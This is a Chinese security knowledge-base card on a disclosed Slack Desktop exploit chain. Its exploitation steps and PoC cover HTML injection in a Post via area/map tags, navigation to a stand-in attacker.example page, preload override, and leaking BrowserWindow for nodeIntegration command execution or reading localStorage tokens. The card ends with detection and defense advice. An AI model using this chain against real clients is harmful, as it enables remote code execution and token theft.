---
id: web-generic-xss-slack-post-area-map-electron-preload-rce
title: Slack Post 富文本 HTML 注入（area/map 绕过标签黑名单）→ 应用内跳转覆盖 Electron preload → nodeIntegration RCE
type: scenario
domain: web
path: web/generic/xss
technique: slack-post-area-map-html-injection-electron-rce
tags:
- xss
- html-injection
- electron
- nodeintegration
- preload
- rce
- desktop
- tag-blacklist-bypass
- slack
cve: []
severity: critical
confidence: high
status: verified
affected_versions: Slack Desktop 4.2、4.3.2（Mac/Windows/Linux，原文称适用于当时最新版本）
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V986
  verified_at: '2026-11-21T02:13:54+08:00'
  notes: 已对照原文及9张图核对：Slack Post JSON full/preview 可编辑注入，黑名单禁script/iframe/applet/meta/form且a[target]被改_blank，但area/map未覆盖；img usemap+area target=_self 应用内跳转到攻击者HTML，覆盖window.desktop、window.open泄漏BrowserWindow构造器、nodeIntegration=true新窗口require child_process执行命令，与原文及图07-09一致；affected_versions按原文明确标注Slack Desktop 4.2/4.3.2（Mac/Windows/Linux）；卡内核查无来源字段/原文链接/署名信息；未执行PoC。
url: /docs/web/generic/xss/web-generic-xss-slack-post-area-map-electron-preload-rce/
draft: false
kb_aliases:
- Slack Desktop RCE
- usemap area XSS
- area target=_self 应用内跳转
- window.desktop 覆盖
- BrowserWindow 构造器泄漏
- Slack Post HTML 注入
---

## 一句话结论

Slack Post 的 JSON 渲染字段可直接编辑并注入 HTML：虽然 `script/iframe/applet/meta/form` 被禁用、`<a>` 的 `target` 被强制改成 `_blank`，但 `<area target="_self">` 未被限制；把 `<img usemap>` + `<map><area>` 放进 Post 的 `preview`，受害者点击图片热区就会在 Slack Desktop 窗口内跳转到攻击者 HTML，该页面覆盖 preload 暴露的 `window.desktop`、用 `window.open` 泄漏 `BrowserWindow` 构造器，再以 `nodeIntegration: true` 新建窗口执行 `require('child_process')`，实现任意命令执行。

## 原理

- Slack Post 以文件形式存储，内容是 JSON：`{"full":"<p>content</p>","preview":"<p>content</p>"}`；渲染时 `preview` 被当作 HTML 解析，因此直接编辑该 JSON 即可注入标签。
- 富文本清洗是黑名单式：禁用 `iframe`、`applet`、`meta`、`script`、`form`，并把 `A` 标签的 `target` 覆盖为 `_blank`，同时有 CSP 禁止内联 JS；但 `area`/`map` 不在限制范围内，`area` 的 `target` 也不被覆盖。
- `<img usemap="#slack-img">` 把整张图（宽高设成 10000）绑定到 `<map><area coords="10000,10000 0,0" href=... target="_self">`，点击图片任意位置即触发导航；`target="_self"` 让跳转发生在 Slack Desktop 的内嵌渲染窗口，而不是系统浏览器。
- 跳转目标可以是攻击者 HTTPS 站点，也可以是 files.slack.com 上托管的 HTML（见关联卡）；后者处于 Slack 信任域，更容易通过客户端对来源的限制。
- Slack Desktop 基于 Electron，preload 向页面暴露了 `window.desktop`（delegate/window 等封装）。页面脚本可以改写 `window.desktop.delegate`、`window.desktop.window`，再调用 `window.open('about:blank')` 取得窗口代理对象，其 `constructor` 即 `BrowserWindow` 类。
- 用泄漏的构造器新建 `BrowserWindow({webPreferences:{nodeIntegration:true}})`，新窗口页面拥有完整 Node 能力，`webContents.executeJavaScript('require("child_process").exec(...)')` 即执行任意命令。关键点是：即使主窗口限制了 Node，页面脚本也能自行创建一个绕过限制的窗口。
- 不开 nodeIntegration 时同样可新建窗口加载 `app.slack.com`，通过 `executeJavaScript` 读取 `localStorage`（workspace 配置、token 等），证明私有数据可被读取。

## 触发条件

- 攻击者是目标工作区成员（能创建/编辑 Post 并分享给受害者），或能向受害者投递带链接的 Post。
- 受害者使用受影响版本的 Slack Desktop（原文 4.2、4.3.2，Mac/Windows/Linux），点击 Post 中的图片。
- 富文本清洗仅黑名单禁标签，未处理 `area/map/usemap` 与 `target`。
- Slack Desktop 的 preload 对所有加载页面暴露 `window.desktop`，且未校验页面来源。

## 利用步骤

1. 上传一张图片到 Slack 作为 `usemap` 底图，取得其 `files-tmb` 地址（CSP 通常只允许 Slack 自身图片源）。
2. 准备 RCE HTML 并托管：攻击者 HTTPS 站点，或用邮件方式上传到 files.slack.com（见关联卡）。
3. 在 Slack 中创建 Post，通过 `/api/files.info` 取到 `url_private`（`https://files.slack.com/files-pri/{TEAM_ID}-{FILE_ID}/TITLE`），直接访问可见 JSON 结构。
4. 编辑 JSON 注入 payload：Web UI `https://{team}.slack.com/files/{MEMBER_ID}/{FILE_ID}/title/edit` 直接改；或上传 `.json` 后拦截 `/api/files.edit`，把 `filetype` 改为 `docs` 保存。
5. `preview` 填入 img/map/area payload（`full` 可为任意文本）；保存后 Post 预览即为可点击图片。
6. 把 Post 分享到频道或私聊受害者；受害者点击图片后，Slack Desktop 内嵌窗口导航到 payload 页。
7. payload 页执行 `window.desktop` 覆盖 → `bw = window.open('about:blank')` → `nbw = new bw.constructor({show:false, webPreferences:{nodeIntegration:true}})` → `nbw.loadURL('about:blank')` → `nbw.webContents.executeJavaScript('this.require("child_process").exec("calc")')`，验证命令执行。
8. 变体：去掉 nodeIntegration，`nbw.loadURL('https://app.slack.com/robots.txt')` 后 `executeJavaScript('alert(JSON.stringify(localStorage))')`，读取登录令牌与工作区配置。

## PoC

```json
{
  "full": "asd",
  "preview": "<img src=\"https://files.slack.com/files-tmb/<TEAM>-<FILE>/image.png\" width=\"10000\" height=\"10000\" usemap=\"#slack-img\"><map name=\"slack-img\"><area shape=\"rect\" coords=\"10000,10000 0,0\" href=\"https://attacker.example/t.html\" target=\"_self\"></map>"
}
```

```html
<!-- t.html：在 Slack Desktop 渲染进程中执行 -->
<html><body><script>
window.desktop.delegate = {}
window.desktop.delegate.canOpenURLInWindow = () => true
window.desktop.window = {}
window.desktop.window.open = () => 1
bw = window.open('about:blank')                       // 泄漏 BrowserWindow 类
nbw = new bw.constructor({show: false, webPreferences: {nodeIntegration: true}})
nbw.loadURL('about:blank')
nbw.webContents.executeJavaScript('this.require("child_process").exec("calc")')
</script></body></html>
```

## 变体与关联

- 变体：黑名单漏掉的不止 `area`；`map/usemap`、`svg`、`object` 等未覆盖元素都可能成为导航/执行载体，重点是找"没被列进黑名单且能触发导航"的标签。
- 变体：任意 XSS 或应用内重定向漏洞都可能提供同样的 Electron 上下文入口；文章明确说该链也可由任意 XSS/应用内跳转实现。
- 变体：同一 preload 覆盖手法可在不开 nodeIntegration 时读取 app.slack.com 的 localStorage，获取账号恢复/会话数据。
- 关联：[[web-generic-xss-email-to-slack-files-stored-xss]]（同一报告：邮件 HTML 未过滤存储于 files.slack.com，可作为本链的 payload 托管）。
- 关联：[[web-generic-xss-electron-nodeintegration-renderer-rce]]、[[web-generic-xss-xmind2020-topic-audio-onerror-electron-rce]]、[[web-generic-xss-electron-preload-exposed-require-file-system-abuse]]（Electron 渲染进程/XSS→RCE 家族）。
- 影响边界：需要受害者点击 Post 图片；Slack Web 版没有 `window.desktop` 与 Electron 上下文，链不成立；修复后 target/area 被过滤或窗口创建被限制时链失效。

## 检测与防御

- 检测：Post 文件 JSON 中出现 `usemap`/`map`/`area` 标签；富文本清洗规则是否遗漏 `area`、`map`、`target`、`formaction` 等导航属性。
- 检测：Slack Desktop 客户端日志中出现应用内窗口加载外部域名后创建新 BrowserWindow 的行为；preload API 被页面脚本改写。
- 防御：富文本改为白名单 sanitizer，禁止 `area/map/usemap` 并统一重写所有导航 target；应用内一律用系统浏览器打开外部链接，不在 Electron 窗口加载不可信 HTML。
- 防御：preload 只向可信 origin 暴露最小 API 并用 `contextBridge` 隔离；对所有新窗口强制 `nodeIntegration:false`、`contextIsolation:true`、`sandbox:true`，禁止页面脚本自建窗口或覆盖 delegate。
